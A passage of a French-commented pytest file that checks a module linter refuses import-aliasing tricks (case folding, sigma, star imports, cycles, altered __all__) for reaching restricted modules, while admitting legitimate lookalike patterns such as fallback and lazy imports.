        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r6_c5_casse_frere_etoile": (_t28i("from .pkg import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil as Aide\nfrom .lien import *\n",
        "pkg/lien.py": "from . import Aide as aide\n", "pkg/outil.py": "import os as X\nimport re as Y\n",
        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r6_c5_all_tranche": (_t28i("from .pkg import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from .lien import *\n",
        "pkg/lien.py": "from . import outil as aide\n__all__ = []\n__all__[0:0] = ['aide']\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    # Routes anciennes trouvees par la re-verification de fin5. Casse :
    # l'import de Python compare les noms exacts (`Aide` n'est pas aide.py),
    # le linter trouvait aide.py (is_file insensible a la casse sous Windows).
    "r7_casse_liaison_du_paquet": (_t28i("from .pkg import Aide\n", "        Aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil as Aide\n", "pkg/outil.py": "import os as X\n",
        "pkg/aide.py": "import json as X\n"}, {"A020 module.py"}),
    "r7_casse_par_frere": (_t28i("from .pkg import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil as Aide\nfrom .lien import aide\n",
        "pkg/lien.py": "from . import Aide as aide\n", "pkg/outil.py": "import os as X\n",
        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r7_casse_lecteur_frere": (_t28i("from .pkg import b\n", "        b.go()\n"), {
        "pkg/__init__.py": "from . import outil as Aide\n", "pkg/outil.py": "import os as X\n",
        "pkg/aide.py": "import json as X\n",
        "pkg/b.py": "from . import Aide\n\n\ndef go():\n    Aide.X.replace('a', 'b')\n"},
        {"A020 b.py"}),
    # Sigma : NTFS confond majuscule et minuscule, str.lower() donne le sigma
    # final ; le paquet aide<SIGMA>/ a cote de aide<sigma>.py.
    "r7_sigma_paquet_a_cote": (_t28i("from .pkg import aide\N{GREEK CAPITAL LETTER SIGMA}\n",
                                     "        aide\N{GREEK CAPITAL LETTER SIGMA}.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "", "pkg/aide\N{GREEK SMALL LETTER SIGMA}.py": "import json as X\n",
        "pkg/aide\N{GREEK CAPITAL LETTER SIGMA}/__init__.py": "import os as X\n"},
        {"A013 aide\N{GREEK SMALL LETTER SIGMA}.py", "A020 module.py"}),
    "r7_sigma_liaison_du_paquet": (_t28i("from .pkg import aide\N{GREEK CAPITAL LETTER SIGMA}\n",
                                         "        aide\N{GREEK CAPITAL LETTER SIGMA}.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil as aide\N{GREEK CAPITAL LETTER SIGMA}\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide\N{GREEK SMALL LETTER SIGMA}.py": "import json as X\n"},
        {"A020 module.py"}),
    # Nom pose par l'import : `from .aide import f` met `aide` dans le paquet
    # (module.py pour la racine, __init__.py), ou `aide.X` s'ecrit sans import.
    "r7_implicite_module": (_t28i("from .aide import f\n", "        f()\n        aide.X.replace('a', 'b')\n"), {
        "aide.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A020 module.py"}),
    "r7_implicite_init": (_t28i("from .pkg import go\n", "        go()\n"), {
        "pkg/__init__.py": "from .aide import f\n\n\ndef go():\n    f()\n    aide.X.replace('a', 'b')\n",
        "pkg/aide.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A020 __init__.py"}),
    "r7_implicite_init_sans_import": (_t28i("from .pkg.aide import f\nfrom .pkg import go\n",
                                            "        f()\n        go()\n"), {
        "pkg/__init__.py": "def go():\n    aide.X.replace('a', 'b')\n",
        "pkg/aide.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A020 __init__.py"}),
    "r7_implicite_etoile_frere": (_t28i("from .aide import f\nfrom .outil import go\n",
                                        "        f()\n        go()\n"), {
        "aide.py": "import os as X\n\n\ndef f():\n    return 1\n",
        "outil.py": "from . import *\n\n\ndef go():\n    aide.X.replace('a', 'b')\n"}, {"A013 outil.py"}),
    "r7_implicite_etoile_parent": (_t28i("from .aide import f\nfrom .pkg import aide as a2\n",
                                         "        f()\n        a2.X.replace('a', 'b')\n"), {
        "aide.py": "import os as X\n\n\ndef f():\n    return 1\n", "pkg/__init__.py": "from .. import *\n",
        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    # Re-verification de fin7 : un import relatif qui vise le fichier qui
    # l'ecrit, un nom que l'import remplace, un dossier sans __init__.py
    # employe, tests/ sous un sous-paquet, un __all__ modifie ailleurs.
    "r8_import_de_soi_meme": (_t28i("import os as j\nfrom . import j as j2\n",
                                    "        j2.replace('a', 'b')\n"), {}, {"A013 module.py"}),
    "r8_paquet_s_importe_lui_meme": (_t28i("from .pkg import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil as Aide\nfrom . import Aide as aide\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r8_nom_remplace_par_l_import": (_t28i("from . import outil as aide\nfrom .aide import f\n",
                                           "        f()\n        aide.X.replace('a', 'b')\n"), {
        "aide.py": "import os as X\n\n\ndef f():\n    return 1\n", "outil.py": "import json as X\n"},
        {"A013 module.py"}),
    "r8_dossier_sans_init_employe": (_t28i("from .ns.aide import f\n",
                                           "        f()\n        ns.aide.X.replace('a', 'b')\n"), {
        "ns/aide.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A013 module.py"}),
    "r8_tests_sous_un_sous_paquet": (_t28i("from .pkg.tests import f\nfrom .pkg import go\n",
                                           "        f()\n        go()\n"), {
        "pkg/__init__.py": "def go():\n    tests.X.replace('a', 'b')\n",
        "pkg/tests/__init__.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A013 module.py"}),
    "r8_etoile_tests_par_all_modifie": (_t28i("from .pkg import *\n"), {
        "pkg/__init__.py": "__all__ = ['f']\n__all__[0:0] = ['tests']\n\n\ndef f():\n    return 1\n",
        "pkg/tests/__init__.py": "X = 1\n"}, {"A013 module.py"}),
    "r8_etoile_all_modifie_ailleurs": (_t28i("from . import pkg\nfrom .pkg import *\n",
                                             "        pkg.__all__.append('aide')\n"
                                             "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "__all__ = ['f']\nfrom .aide import f\n",
        "pkg/aide.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A020 module.py"}),
    # Relecture de fin8 : un corps de classe lit le nom global (LOAD_NAME) ;
    # import de soi-meme d'un sous-fichier au nom deja lie ; __init__.py a la
    # racine, jamais execute ; etoile qui lie un sous-fichier a un autre
    # fichier ; tests/ par un import absolu.
    "r9_corps_de_classe": (_t28i("from .aide import f\n\n\nclass K:\n    R = aide.X.replace\n    aide = None\n",
                                 "        f()\n        K.R('a', 'b')\n"), {
        "aide.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A020 module.py"}),
    "r9_soi_meme_sous_fichier_deja_lie": (_t28i("import os as j\nfrom . import j as j2\n",
                                                "        j2.replace('a', 'b')\n"), {
        "j.py": "import json as X\n"}, {"A013 module.py"}),
    "r9_init_a_la_racine": (_t28i("import os as j\nfrom . import j as j2\n",
                                  "        j2.replace('a', 'b')\n"), {"__init__.py": ""},
        {"A013 __init__.py"}),
    "r9_etoile_lie_un_sous_fichier": (_t28i("from .outils import *\nfrom .aide import f\n",
                                            "        f()\n        aide.X.replace('a', 'b')\n"), {
        "outils.py": "from . import outil as aide\n", "outil.py": "import json as X\n",
        "aide.py": "import os as X\n\n\ndef f():\n    return 1\n"}, {"A013 module.py"}),
    "r9_tests_par_import_absolu": (_t28i("import pkg.tests.aide\n",
                                         "        pkg.tests.aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "", "pkg/tests/__init__.py": "",
        "pkg/tests/aide.py": "import os as X\n"}, {"A013 module.py"}),
}


@pytest.mark.parametrize("nom", sorted(T28I_REFUS))
def test_t28i_contournement_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28I_REFUS[nom]
    d = make_module(f"t28i_{nom[:34]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    vus = {f"{i.code} {Path(i.path).name}" for i in report.errors}
    assert attendus <= vus, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                             for i in report.issues]


# Cycle de 4 fichiers qui s'importent paresseusement par nom.
_T28I_CYCLE4 = {f"b{j}.py": (f"import json\n\nJ{j} = json\n\n\ndef g{j}():\n"
                             f"    from .b{(j + 1) % 4} import g{(j + 1) % 4}\n"
                             f"    return g{(j + 1) % 4}\n") for j in range(4)}

# nom -> (module.py, autres fichiers) : voisins legitimes, admis.
T28I_LEGITIMES: dict[str, tuple[str, dict[str, str]]] = {
    # Constat 6 : cycles d'imports relatifs ordinaires (admis comme avant la vague 7).
    "cycle_type_checking": (_t28i(
        "from .aide import normaliser\n", "        _ = normaliser(target.value)\n"),
        {"aide.py": ("from __future__ import annotations\n\nfrom typing import TYPE_CHECKING\n\n"
                     "if TYPE_CHECKING:\n    from .module import Module\n\n\n"
                     "def normaliser(s: str, m: Module | None = None) -> str:\n"
                     "    return s.strip().lower()\n")}),
    "cycle_import_paresseux": (_t28i(
        "from . import aide\n\nUA = 'cosint-test'\n", "        _ = aide.entetes()\n"),
        {"aide.py": "def entetes():\n    from .module import UA\n    return {'User-Agent': UA}\n"}),
    "cycle_deux_aides_paresseuses": (_t28i("from .a import fa\n", "        _ = fa()\n"), {
        "a.py": "def fa():\n    from .b import fb\n    return fb()\n",
        "b.py": "def fb():\n    from .a import fa\n    return 1 if fa else 0\n"}),
    "cycle_constante_du_module_principal": (_t28i(
        "from .outils import url\n\nBASE = 'https://example.org/'\n", "        _ = url(target.value)\n"),
        {"outils.py": "def url(nom):\n    from . import module\n    return module.BASE + nom\n"}),
    "cycle_quatre_fichiers_paresseux": (_t28i("from .b0 import g0\n", "        _ = g0()\n"),
                                        _T28I_CYCLE4),
    # Constat 2 : comparaison et isinstance qui ne passent le module a aucun code du fichier.
    "isinstance_types_natifs": (_t28i(
        "", "        x = target.value\n        if isinstance(x, (int, str)):\n            pass\n"), {}),
    "isinstance_moduletype": (_t28i(
        "import json\nimport types\n",
        "        m = json\n        if isinstance(m, types.ModuleType):\n            m.dumps({})\n"), {}),
    "module_is_none": (_t28i(
        _T28I_J, "        m = json\n        if m is None or m is not None:\n            m.dumps({})\n"), {}),
    "module_compare_a_des_constantes": (_t28i(
        _T28I_J, "        m = json\n        if m == 'x' or m in ('a', 'b') or m != 'y' or m not in ['z']:\n"
        "            pass\n"), {}),
    # Reparation 2 : `json == urllib.parse` est refuse (r2b_deux_modules_compares) ;
    # `is` / `is not` restent permis.
    "modules_compares_par_is": (_t28i(
        "import json\nimport urllib.parse\n",
        "        if json is urllib.parse or json is not urllib.parse:\n            pass\n"), {}),
    "environ_isinstance_type_natif": (_t28i(
        "import os\n", "        if isinstance(os.environ, dict):\n            pass\n"), {}),
    # Constat 1 : chaines d'alias ordinaires.
    "chaine_d_alias_dans_l_ordre": (_t28i(
        _T28I_J, "        a = json\n        b = a\n        c = b\n        c.dumps({})\n"), {}),
    "chaine_de_50_maillons_dans_l_ordre": (_t28i(
        _T28I_J + "\nc0 = json\n" + "".join(f"c{i} = c{i - 1}\n" for i in range(1, 50)),
        "        c49.dumps({})\n"), {}),
    "depaquetage_de_fonctions": (_t28i(
        "import json\nimport os\n", "        d, s = json.dumps, os.sep\n        _ = d({}) + s\n"), {}),
    # Constat 5 / N7 : import absolu d'un fichier du module, usage ordinaire.
    "import_absolu_d_une_fonction": (_t28i(
        "from aide import normaliser\n", "        _ = normaliser(target.value)\n"),
        {"aide.py": "def normaliser(s):\n    return s.strip()\n"}),
    "import_absolu_appel_par_attribut": (_t28i(
        "import aide\n", "        _ = aide.normaliser(target.value)\n"),
        {"aide.py": "import json\n\n\ndef normaliser(s):\n    return json.dumps(s.strip())\n"}),
    "import_absolu_d_un_paquet": (_t28i(
        "from outils import aide\n", "        _ = aide.normaliser(target.value)\n"),
        {"outils/__init__.py": "",
         "outils/aide.py": "import json\n\n\ndef normaliser(s):\n    return json.dumps(s)\n"}),
    "stdlib_du_meme_nom_qu_un_fichier": (_t28i(_T28I_J, "        _ = json.dumps({})\n"),
                                         {"json.py": "X = 1\n"}),
    "motif_classe_d_un_paquet": (_t28i_motif("import ipaddress\n", "ipaddress.IPv4Address"), {}),
    "motif_type_natif_aide_non_importee": (_t28i_motif("", "str"), {"aide.py": _T28I_APPEL}),
    # N8 : fichier d'un dossier sans __init__.py importe par son nom complet.
    "fichier_d_un_dossier_sans_init": (_t28i("from .outils.aide import f\n", "        _ = f()\n"),
                                       {"outils/aide.py": ("import json\n\n\ndef f():\n"
                                                           "    return json.dumps({})\n")}),
    "multi_fichiers_ordinaire": (_t28i(
        "from . import aide\nfrom .constantes import SITES\n",
        "        _ = aide.normaliser(target.value), SITES\n"),
        {"aide.py": ("import json\nimport re\n\nfrom .constantes import SITES\n\n\n"
                     "def normaliser(s):\n    return json.dumps(re.sub('a', '', s)) if SITES else s\n"),
         "constantes.py": "SITES = {'a': 'https://example.org/{}'}\n"}),
    # ---- Reparation 2 : voisins legitimes.
    # A : global d'un autre nom a cote d'un motif d'une classe d'un paquet.
    "r2a_global_d_un_autre_nom": (_t28i_motif(
        "from ipaddress import IPv4Address as K\n\nCOMPTE = 0\n\n\ndef compter():\n"
        "    global COMPTE\n    COMPTE += 1\n", "K"), {}),
    # B : comparaison de resultats d'appels de fonctions de modules.
    "r2b_resultats_d_appels_compares": (_t28i(
        _T28I_J + _T28I_U, "        if json.dumps({}) == urllib.parse.quote('x'):\n            pass\n"), {}),
    # F : import etoile, isinstance d'une valeur qui n'est pas un module.
    "r2f_etoile_isinstance_d_une_valeur": (_t28i(
        "from .aide import *\n", "        if isinstance(target.value, int):\n            pass\n"),
        {"aide.py": "X = 1\n"}),
    # G : fichier et paquet de noms differents ; dossier de donnees homonyme sans __init__.py.
    "r2g_fichier_et_paquet_de_noms_differents": (_t28i(
        "from .aide import f\nfrom .outils.texte import X\n", "        _ = f(), X\n"),
        {"aide.py": "def f():\n    return 1\n", "outils/__init__.py": "", "outils/texte.py": "X = 1\n"}),
    "r2g_dossier_de_donnees_homonyme": (_t28i("from .aide import f\n", "        _ = f()\n"),
                                        {"aide.py": "def f():\n    return 1\n",
                                         "aide/donnees.json": "{}\n"}),
    # H : import relatif dans un fichier importe.
    "r2h_import_relatif_dans_un_fichier_importe": (_t28i("from .aide import o\n", "        _ = o.sep\n"),
                                                   {"aide.py": "from .outil import o\n",
                                                    "outil.py": "import os as o\n"}),
    # I : le paquet importe son sous-fichier, ou reexporte un objet homonyme du fichier.
    "r2i_paquet_importe_son_sous_fichier": (_t28i("from .outils import aide\n", "        _ = aide.o.sep\n"),
                                            {"outils/__init__.py": "from . import aide\n",
                                             "outils/aide.py": "import os as o\n"}),
    "r2i_paquet_reexporte_un_objet_homonyme": (_t28i(
        "from .outils import parse\n", "        _ = parse('x')\n"),
        {"outils/__init__.py": "from .parse import parse\n",
         "outils/parse.py": "def parse(s):\n    return s\n"}),
    # J, K : meme import dans une fonction ; deux fonctions soeurs.
    "r2k_meme_import_dans_une_fonction": (_t28i(
        "import json as a\n\n\ndef f():\n    import json as a\n    return a.dumps({})\n",
        "        a.dumps({})\n"), {}),
    "r2k_deux_fonctions_soeurs": (_t28i(
        "", "        pass\n", "\n\ndef f():\n    import json as m\n    return m.dumps({})\n\n\n"
        "def g():\n    import shlex as m\n    return m.quote('x')\n"), {}),
    # C, L : cycles de fichiers entiers, chemins qui ne reviennent pas par le cycle.
    "r2c_cycle_de_fichiers_entiers": (_t28i(
        "from . import a\n", "        _ = a.json.dumps({}), a.b.f()\n"),
        {"a.py": "import json\nfrom . import b\n",
         "b.py": "from . import a\n\n\ndef f():\n    return a.json.dumps({})\n"}),
    "r2c_cycle_paresseux_fichier_entier": (_t28i("from . import a\n", "        _ = a.g()\n"),
                                           {"a.py": "import json\n\n\ndef g():\n    from . import b\n"
                                                    "    return json.dumps({}) if b else ''\n",
                                            "b.py": "from . import a\n"}),
    # M : un fichier du module nomme cli.py, importe en relatif.
    "r2m_fichier_du_module_nomme_cli": (_t28i("from . import cli\n", "        _ = cli.X\n"),
                                        {"cli.py": "X = 1\n"}),
    # Reparation 3, item 1 : idiomes de repli (un nom, deux imports) admis
    # quand chaque cible passe la relecture du fichier.
    "r3_repli_try_ujson_json": (_t28i(
        "try:\n    import ujson as json\nexcept ImportError:\n    import json\n",
        "        _ = json.loads('{}')\n"), {}),
    "r3_repli_try_tomllib_tomli": (_t28i(
        "try:\n    import tomllib\nexcept ImportError:\n    import tomli as tomllib\n",
        "        _ = tomllib.loads('a = 1')\n"), {}),
    "r3_repli_try_lxml_etree": (_t28i(
        "try:\n    from lxml import etree\nexcept ImportError:\n    from xml.etree import ElementTree as etree\n",
        "        _ = etree.fromstring('<a/>')\n"), {}),
    "r3_repli_version_info": (_t28i(
        "import sys\n\nif sys.version_info >= (3, 11):\n    import tomllib\nelse:\n    import tomli as tomllib\n",
        "        _ = tomllib.loads('a = 1')\n"), {}),
    "r3_repli_deux_fonctions": (_t28i(
        "try:\n    from orjson import dumps\nexcept ImportError:\n    from json import dumps\n",
        "        _ = dumps({})\n"), {}),
    "r3_repli_yaml_chargeurs_surs": (_t28i(
        "import yaml\n\ntry:\n    from yaml import CSafeLoader as Chargeur\nexcept ImportError:\n"
        "    from yaml import SafeLoader as Chargeur\n",
        "        _ = yaml.load(target.value, Loader=Chargeur)\n"), {}),
    "r3_repli_typing_extensions": (_t28i(
        "try:\n    from typing import Self\nexcept ImportError:\n    from typing_extensions import Self\n",
        "        _ = 'Self' if Self else ''\n"), {}),
    "r3_repli_plateforme": (_t28i(
        "import os\n\nif os.name == 'nt':\n    from ntpath import normcase\nelse:\n"
        "    from posixpath import normcase\n", "        _ = normcase(target.value)\n"), {}),
    "r3_replis_cumules": (_t28i(
        "import datetime\nimport logging\nimport sys\n\ntry:\n    import ujson as json\n"
        "except ImportError:\n    import json\n\nif sys.version_info >= (3, 11):\n    import tomllib\n"
        "else:\n    import tomli as tomllib\n\ntry:\n    from orjson import dumps\nexcept ImportError:\n"
        "    from json import dumps\n\n\ndef horodatage():\n    from datetime import datetime\n"
        "    return datetime.now()\n",
        "        niveau = logging.INFO\n        if not target.value:\n            niveau = logging.DEBUG\n"
        "        statut = ModuleStatus.OK\n        if not target.value:\n"
        "            statut = ModuleStatus.DEGRADED\n"
        "        _ = json.loads('{}'), tomllib.loads('a = 1'), dumps({}), horodatage()\n"
        "        _ = datetime.date.today(), niveau, statut\n"), {}),
    "r3_fichier_importe_liaison_simple": (_t28i("from .aide import a\n", "        _ = a.loads('{}')\n"),
                                          {"aide.py": "import json as a\n"}),
    # Constat c1 : module importe au niveau du module, classe ou fonction du
    # meme nom importee dans une fonction.
    "r3_c1_datetime_module_et_classe": (_t28i(
        "import datetime\n\n\ndef maintenant():\n    from datetime import datetime\n    return datetime.now()\n",
        "        _ = datetime.date.today(), maintenant()\n"), {}),
    "r3_c1_escape_deux_sources": (_t28i(
        "from html import escape\n\n\ndef xml_sur(s):\n    from xml.sax.saxutils import escape\n"
        "    return escape(s)\n", "        _ = escape(target.value), xml_sur(target.value)\n"), {}),
    "r3_c1_time_module_et_fonction": (_t28i(
        "import time\n\n\ndef horloge():\n    from time import time\n    return time()\n",
        "        _ = time.monotonic(), horloge()\n"), {}),
    "r3_c1_quote_deux_fonctions": (_t28i(
        "from urllib.parse import quote\n\n\ndef q(s):\n    from urllib.parse import quote_plus as quote\n"
        "    return quote(s)\n", "        _ = quote(target.value), q(target.value)\n"), {}),
    # Constat c2 : attributs de modules reaffectes.
    "r3_c2_statut_reaffecte": (_t28i(
        "", "        statut = ModuleStatus.OK\n        if not target.value:\n"
            "            statut = ModuleStatus.DEGRADED\n        _ = statut\n"), {}),
    "r3_c2_niveau_logging": (_t28i(
        "import logging\n", "        niveau = logging.INFO\n        if target.value:\n"
                            "            niveau = logging.DEBUG\n        _ = niveau\n"), {}),
    "r3_c2_hash_choisi": (_t28i(
        "import hashlib\n", "        h = hashlib.sha256\n        if target.value == 'md5':\n"
                            "            h = hashlib.md5\n        _ = h(b'x').hexdigest()\n"), {}),
    "r3_c2_http_status": (_t28i(
        "from http import HTTPStatus\n", "        code = HTTPStatus.OK\n        if not target.value:\n"
                                         "            code = HTTPStatus.NOT_FOUND\n        _ = int(code)\n"), {}),
    "r3_c2_drapeaux_re": (_t28i(
        "import re\n", "        d = re.I\n        if target.value:\n            d = re.M\n"
                       "        _ = re.compile('x', d)\n"), {}),
    "r3_c2_serialiseur": (_t28i(
        "import json\nimport pprint\n", "        f = json.dumps\n        if target.value:\n"
                                        "            f = pprint.pformat\n        _ = f({})\n"), {}),
    # Constat c3 : un fichier frere lu par `from . import x` (fichier, objet de module.py).
    "r3_c3_frere_fichier": (_t28i("from . import b\n"), {
        "aide.py": "import json as X\n", "b.py": "from . import aide\n\nY = aide.X.dumps({})\n"}),
    "r3_c3_frere_constante_de_module_py": (_t28i("LIMITE = 3\nfrom . import b\n"), {
        "b.py": "from . import LIMITE\n\nY = LIMITE + 1\n"}),
    "r3_c3_stdlib_homonyme_non_lu_par_un_frere": (_t28i("import json\nfrom . import b\n",
                                                        "        _ = json.dumps({})\n"),
                                                  {"json.py": "X = 1\n", "b.py": "from .json import X\n\nY = X\n"}),
    # Constat c4 : un attribut ou une variable nommes main.
    "r3_c4_nom_main": (_t28i("", "        main = target.value\n        _ = main\n"), {}),
    # Constat c5 : paquet qui importe son sous-fichier sous son propre nom.
    "r3_c5_paquet_lie_son_sous_fichier": (_t28i(
        "from .pkg import aide\n", "        _ = aide.X.dumps({})\n"), {
        "pkg/__init__.py": "from . import aide\n", "pkg/aide.py": "import json as X\n"}),
    "r3_c5_paquet_autre_nom": (_t28i(
        "from .pkg import outil\n", "        _ = outil.X.dumps({})\n"), {
        "pkg/__init__.py": "from . import aide as outil\n", "pkg/aide.py": "import json as X\n"}),
    # Constat c6 : walrus honnete.
    "r3_c6_walrus_honnete": (_t28i(
        "import json\n", "        _ = (d := json).dumps({})\n        if (n := len(target.value)) > 3:\n"
                         "            _ = n\n"), {}),
    # Re-verification du tour 3, c4 : la chaine '__main__' reste permise.
    "r4_c4_chaine_main": (_t28i("", "        _ = '__main__'\n        _ = __name__ == '__main__'\n"), {}),
    # Re-verification du tour 3, c5 : le frere lie le sous-fichier lui-meme, ou
    # seulement des fonctions, ou un fichier sans import.
    "r4_c5_paquet_frere_lie_le_sous_fichier": (_t28i(
        "from .pkg import aide\n", "        _ = aide.X.dumps({})\n"), {
        "pkg/__init__.py": "from .lien import aide\n", "pkg/lien.py": "from . import aide\n",
        "pkg/aide.py": "import json as X\n"}),
    "r4_c5_paquet_etoile_frere_fonctions": (_t28i(
        "from .pkg import aide\n", "        _ = aide.X.dumps({})\n"), {
        "pkg/__init__.py": "from .lien import *\n", "pkg/lien.py": "def f():\n    return 1\n",
        "pkg/aide.py": "import json as X\n"}),
    "r4_c5_paquet_frere_fichier_sans_import": (_t28i(
        "from .pkg import aide\n", "        _ = aide.f()\n"), {
        "pkg/__init__.py": "from .lien import aide\n", "pkg/lien.py": "from . import outil as aide\n",
        "pkg/outil.py": "def f():\n    return 1\n", "pkg/aide.py": "def f():\n    return 2\n"}),
    # Re-verification de c5 : le frere lie le sous-fichier lui-meme et le
    # sous-fichier importe le frere en retour (cycle ordinaire), et un
    # sous-paquet qui prend du parent un nom qui n'est pas un de ses fichiers.
    "r5_c5_cycle_frere_etoile": (_t28i(
        "from .pkg import client, models\n", "        client.fetch(models.Item('a'))\n"), {
        "pkg/__init__.py": "from .client import *\n",
        "pkg/client.py": "import json\nfrom . import models\n\n\ndef fetch(item):\n"
                         "    return json.dumps(item.name)\n",
        "pkg/models.py": "from dataclasses import dataclass\nfrom . import client\n\n\n@dataclass\n"
                         "class Item:\n    name: str\n\n    def go(self):\n"
                         "        return client.fetch(self)\n"}),
    "r5_c5_cycle_frere_from": (_t28i("from .pkg import models\n", "        models.Item('a')\n"), {
        "pkg/__init__.py": "from .client import models, fetch\n",
        "pkg/client.py": "import json\nfrom . import models\n\n\ndef fetch(item):\n"
                         "    return json.dumps(item.name)\n",
        "pkg/models.py": "from dataclasses import dataclass\nfrom . import client\n\n\n@dataclass\n"
                         "class Item:\n    name: str\n\n    def go(self):\n"
                         "        return client.fetch(self)\n"}),
    "r5_c5_cycle_frere_type_checking": (_t28i(
        "from .pkg import fetch, models\n", "        fetch(models.Item('a'))\n"), {
        "pkg/__init__.py": "from .client import *\n",
        "pkg/client.py": "import json\nfrom . import models\n\n\ndef fetch(item):\n"
                         "    return json.dumps(item.name)\n",
        "pkg/models.py": "from __future__ import annotations\nfrom dataclasses import dataclass\n"
                         "from typing import TYPE_CHECKING\nif TYPE_CHECKING:\n    from . import client\n\n\n"
                         "@dataclass\nclass Item:\n    name: str\n    owner: client.Owner | None = None\n"}),
    "r5_c5_cycle_frere_paresseux": (_t28i(
        "from .pkg import fetch, models\n", "        fetch(models.Item('a'))\n"), {
        "pkg/__init__.py": "from .client import *\n",
        "pkg/client.py": "import json\nfrom . import models\n\n\ndef fetch(item):\n"
                         "    return json.dumps(item.name)\n",
        "pkg/models.py": "class Item:\n    def __init__(self, name):\n        self.name = name\n\n"
                         "    def go(self):\n        from . import client\n        return client.fetch(self)\n"}),
    "r5_c5_parent_autre_nom": (_t28i("from .pkg.sub import aide\n", "        _ = aide.X.dumps({})\n"), {
        "pkg/__init__.py": "", "pkg/outil.py": "import os as X\n",
        "pkg/sub/__init__.py": "from .. import outil\n", "pkg/sub/aide.py": "import json as X\n"}),
    # Noms exacts et nom pose par l'import : la classe User de user.py
    # reexportee par le paquet, un nom de fichier de la racine pris comme
    # variable locale, un sous-fichier sans import employe par le paquet.
    "r7_classe_du_sous_fichier": (_t28i("from .models import User\n", "        _ = User('a').nom\n"), {
        "models/__init__.py": "from .user import User\n",
        "models/user.py": "class User:\n    def __init__(self, nom):\n        self.nom = nom\n"}),
    "r7_nom_de_fichier_variable_locale": (_t28i(
        "from .config import charger\n",
        "        config = charger()\n        _ = config.get('a')\n        _ = list(config)\n"), {
        "config.py": "import json\n\n\ndef charger():\n    return json.loads('{}')\n"}),
    "r7_implicite_sans_import": (_t28i("from .pkg import go\n", "        go()\n"), {
        "pkg/__init__.py": "from .aide import f\n\n\ndef go():\n    return aide.f() + f()\n",
        "pkg/aide.py": "def f():\n    return 1\n"}),
    # Un parametre, une variable de comprehension ou une variable locale
    # nommes comme un sous-fichier ne sont pas ce sous-fichier.
    "r8_parametre_nomme_comme_sous_fichier": (_t28i("from .pkg import get\n", "        get()\n"), {
        "pkg/__init__.py": "from .parser import Parser\n\n\ndef get(parser=None):\n"
                           "    parser = parser or Parser()\n    return parser.feed('x')\n",
        "pkg/parser.py": "import html.parser\n\n\nclass Parser(html.parser.HTMLParser):\n    pass\n"}),
    "r8_comprehension_et_lambda": (_t28i(
        "from .fmt import show\n",
        "        _ = [fmt for fmt in ('a', 'b')]\n        _ = (lambda fmt: fmt)(show)\n"), {
        "fmt.py": "import json\n\n\ndef show(x):\n    return json.dumps(x)\n"}),
    "r8_import_absolu_du_meme_fichier": (_t28i("import aide\nfrom .aide import f\n",
                                               "        _ = aide.normaliser(f())\n"), {
        "aide.py": "import json\n\n\ndef f():\n    return 'a'\n\n\ndef normaliser(s):\n"
                   "    return json.dumps(s)\n"}),
}


@pytest.mark.parametrize("nom", sorted(T28I_LEGITIMES))
def test_t28i_voisin_legitime_admis(make_module, nom) -> None:
    code, fichiers = T28I_LEGITIMES[nom]
    d = make_module(f"t28i_ok_{nom[:31]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                       for i in report.errors]


def _t28i_messages(make_module, slug: str, code: str, fichiers: dict[str, str],
                   cle: str) -> list[str]:
    """Messages des refus `cle` ("CODE fichier") d'un module."""
    d = make_module(slug, code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    return [i.message for i in report.errors if f"{i.code} {Path(i.path).name}" == cle]


def test_t28i_cycle_sans_point_fixe_nomme_cause_et_fichier(make_module) -> None:
    """A013 d'un chemin qui revient par un cycle de fichiers importes en
    entier (reparation 2) : le chemin, la cause et le conseil."""
    code, fichiers, _ = T28I_REFUS["c6_cycle_sans_point_fixe"]
    msgs = _t28i_messages(make_module, "t28i_msg_cycle", code, fichiers, "A013 module.py")
    assert any("chemin 'a.b.a' interdit" in m and "cycle d'imports de fichiers entiers" in m
               and "a.<nom>" in m for m in msgs), msgs


def test_t28i_r2_conflit_nomme_le_nom_et_les_imports(make_module) -> None:
    code, fichiers, _ = T28I_REFUS["r2k_import_dans_une_fonction"]
    msgs = _t28i_messages(make_module, "t28i_msg_conflit", code, fichiers, "A020 module.py")
    assert any("nom 'a' lie a plusieurs imports ou alias differents (json, os)" in m
               and "un nom par import" in m for m in msgs), msgs


def test_t28i_r3_conflit_nomme_la_cible_qui_echoue(make_module) -> None:
    """Relecture par cible : le message dit sous quelle cible le fichier echoue."""
    code, fichiers, _ = T28I_REFUS["r3_repli_module_pris_comme_valeur"]
    msgs = _t28i_messages(make_module, "t28i_msg_cible", code, fichiers, "A020 module.py")
    assert any("avec 'j' = ujson : A020" in m for m in msgs), msgs


def test_t28i_r3_fichier_importe_a_plusieurs_cibles_nomme(make_module) -> None:
